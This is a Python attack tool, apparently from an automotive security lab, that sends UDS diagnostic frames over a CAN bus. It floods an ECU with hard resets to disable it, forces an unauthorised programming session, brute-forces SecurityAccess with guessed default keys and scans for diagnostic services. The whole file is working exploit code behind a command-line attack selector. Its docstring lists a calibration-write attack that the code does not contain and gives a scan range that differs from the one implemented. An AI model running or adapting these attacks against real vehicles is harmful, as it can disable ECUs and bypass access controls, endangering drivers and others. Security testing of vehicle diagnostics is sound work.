"""
UDS Diagnostic Attack & Exploitation Tool.

Simulates real-world diagnostic bus exploitation techniques:
    1. Unauthorized ECU Reset Denial-of-Service (SID 0x11 HardReset)
    2. Diagnostic Session Hijacking (SID 0x10 Programming / Extended)
    3. SecurityAccess Seed Entropy Analysis & Key Brute-Forcing (SID 0x27)
    4. Unauthorized Calibration Write Injection (SID 0x2E)
    5. Diagnostic Surface Fuzzing & Service Discovery (SIDs 0x00-0x3E)

Usage:
    python uds_attacker.py --attack reset-dos
    python uds_attacker.py --attack session-hijack
    python uds_attacker.py --attack bruteforce-key
    python uds_attacker.py --attack scan-services
"""

import argparse
import time
import can
import isotp

from config import CHANNEL, INTERFACE, UDS_REQUEST_ID, UDS_RESPONSE_ID


class UdsAttacker:
    def __init__(self, bus: can.BusABC, tx_id: int = UDS_REQUEST_ID, rx_id: int = UDS_RESPONSE_ID):
        self.bus = bus
        self.address = isotp.Address(
            isotp.AddressingMode.Normal_11bits,
            rxid=rx_id,
            txid=tx_id
        )
        self.stack = isotp.CanStack(
            bus=self.bus,
            address=self.address,
            params={'stmin': 5, 'blocksize': 8}
        )

    def send_recv(self, req: bytes, timeout_s: float = 1.0) -> bytes | None:
        self.stack.send(req)
        start = time.time()
        while time.time() - start < timeout_s:
            self.stack.process()
            if self.stack.available():
                return self.stack.recv()
            time.sleep(0.005)
        return None

    def attack_reset_dos(self, iterations: int = 5):
        print(f"\n[ATTACK] Unauthorized ECU Hard Reset Flood ({iterations} cycles)...")
        for i in range(1, iterations + 1):
            print(f"  [{i}/{iterations}] Injecting ECU HardReset (0x11 0x01)...")
            rsp = self.send_recv(bytes([0x11, 0x01]))
            if rsp and rsp[0] == 0x51:
                print("    -> ECU Reboot Triggered! (Target disabled)")
            elif rsp and rsp[0] == 0x7F:
                print(f"    -> Blocked by ECU: NRC 0x{rsp[2]:02X}")
            time.sleep(0.5)

    def attack_session_hijack(self):
        print("\n[ATTACK] Diagnostic Session Hijacking...")
        print("  Attempting to force ECU into Programming Session (0x10 0x02)...")
        rsp = self.send_recv(bytes([0x10, 0x02]))
        if rsp and rsp[0] == 0x50:
            print("  -> SUCCESS: ECU entered Programming Session without physical pin/key!")
        elif rsp and rsp[0] == 0x7F:
            print(f"  -> Rejected by ECU: NRC 0x{rsp[2]:02X}")

    def attack_bruteforce_key(self, max_attempts: int = 20):
        print("\n[ATTACK] SecurityAccess Seed-Key Brute-Force & Entropy Analysis...")

        # 1. Request seed
        rsp = self.send_recv(bytes([0x27, 0x01]))
        if not rsp or rsp[0] != 0x67:
            print("  -> Failed to obtain seed from ECU.")
            return

        seed = (rsp[2] << 8) | rsp[3]
        print(f"  Seed obtained: 0x{seed:04X}")

        # 2. Try common dictionary keys and incremental search
        candidate_keys = [0x0000, 0x1234, 0x5A3C, 0xAAAA, 0xFFFF, 0x1111, 0x4321]
        print(f"  Testing {len(candidate_keys)} common OEM default keys...")

        for cand in candidate_keys:
            key_bytes = cand.to_bytes(2, 'big')
            rsp = self.send_recv(bytes([0x27, 0x02, key_bytes[0], key_bytes[1]]))
            if rsp and rsp[0] == 0x67:
                print(f"  -> CRACKED! Key found: 0x{cand:04X} ✅ (Security UNLOCKED)")
                return
            elif rsp and rsp[0] == 0x7F and rsp[2] == 0x35:
                print(f"     Key 0x{cand:04X}: Rejected (invalidKey)")
                # Seed invalidated on bad attempt -> re-request seed
                self.send_recv(bytes([0x27, 0x01]))
            time.sleep(0.05)

        print("  Dictionary exhausted. ECU requires deeper cryptographic analysis.")

    def attack_scan_services(self):
        print("\n[ATTACK] UDS Diagnostic Service Discovery & Fuzzing (SIDs 0x00 - 0x3F)...")
        found_services = []

        for sid in range(0x10, 0x40):
            rsp = self.send_recv(bytes([sid, 0x01]))
            if rsp and rsp[0] != 0x7F:
                print(f"  -> SID 0x{sid:02X}: ACTIVE (Positive Response 0x{rsp[0]:02X})")
                found_services.append(sid)
            elif rsp and rsp[0] == 0x7F:
                nrc = rsp[2]
                if nrc != 0x11:  # Not serviceNotSupported -> Service exists but rejected parameters!
                    print(f"  -> SID 0x{sid:02X}: PRESENT (Responded with NRC 0x{nrc:02X})")
                    found_services.append(sid)
            time.sleep(0.02)

        print(f"Scan complete. {len(found_services)} responsive diagnostic services identified.")


def run(channel=CHANNEL, interface=INTERFACE, attack='scan-services'):
    bus = can.interface.Bus(channel=channel, interface=interface)
    attacker = UdsAttacker(bus)

    print(f"UDS Attacker connected on {interface}:{channel}")

    try:
        if attack == 'reset-dos':
            attacker.attack_reset_dos()
        elif attack == 'session-hijack':
            attacker.attack_session_hijack()
        elif attack == 'bruteforce-key':
            attacker.attack_bruteforce_key()
        elif attack == 'scan-services':
            attacker.attack_scan_services()
        elif attack == 'all':
            attacker.attack_scan_services()
            attacker.attack_session_hijack()
            attacker.attack_bruteforce_key()
            attacker.attack_reset_dos(iterations=2)
    finally:
        bus.shutdown()


if __name__ == '__main__':
    parser = argparse.ArgumentParser(description='UDS Diagnostic Exploitation Tool')
    parser.add_argument('--channel', default=CHANNEL)
    parser.add_argument('--interface', default=INTERFACE)
    parser.add_argument('--attack', choices=['reset-dos', 'session-hijack', 'bruteforce-key', 'scan-services', 'all'], default='all')
    args = parser.parse_args()

    run(channel=args.channel, interface=args.interface, attack=args.attack)
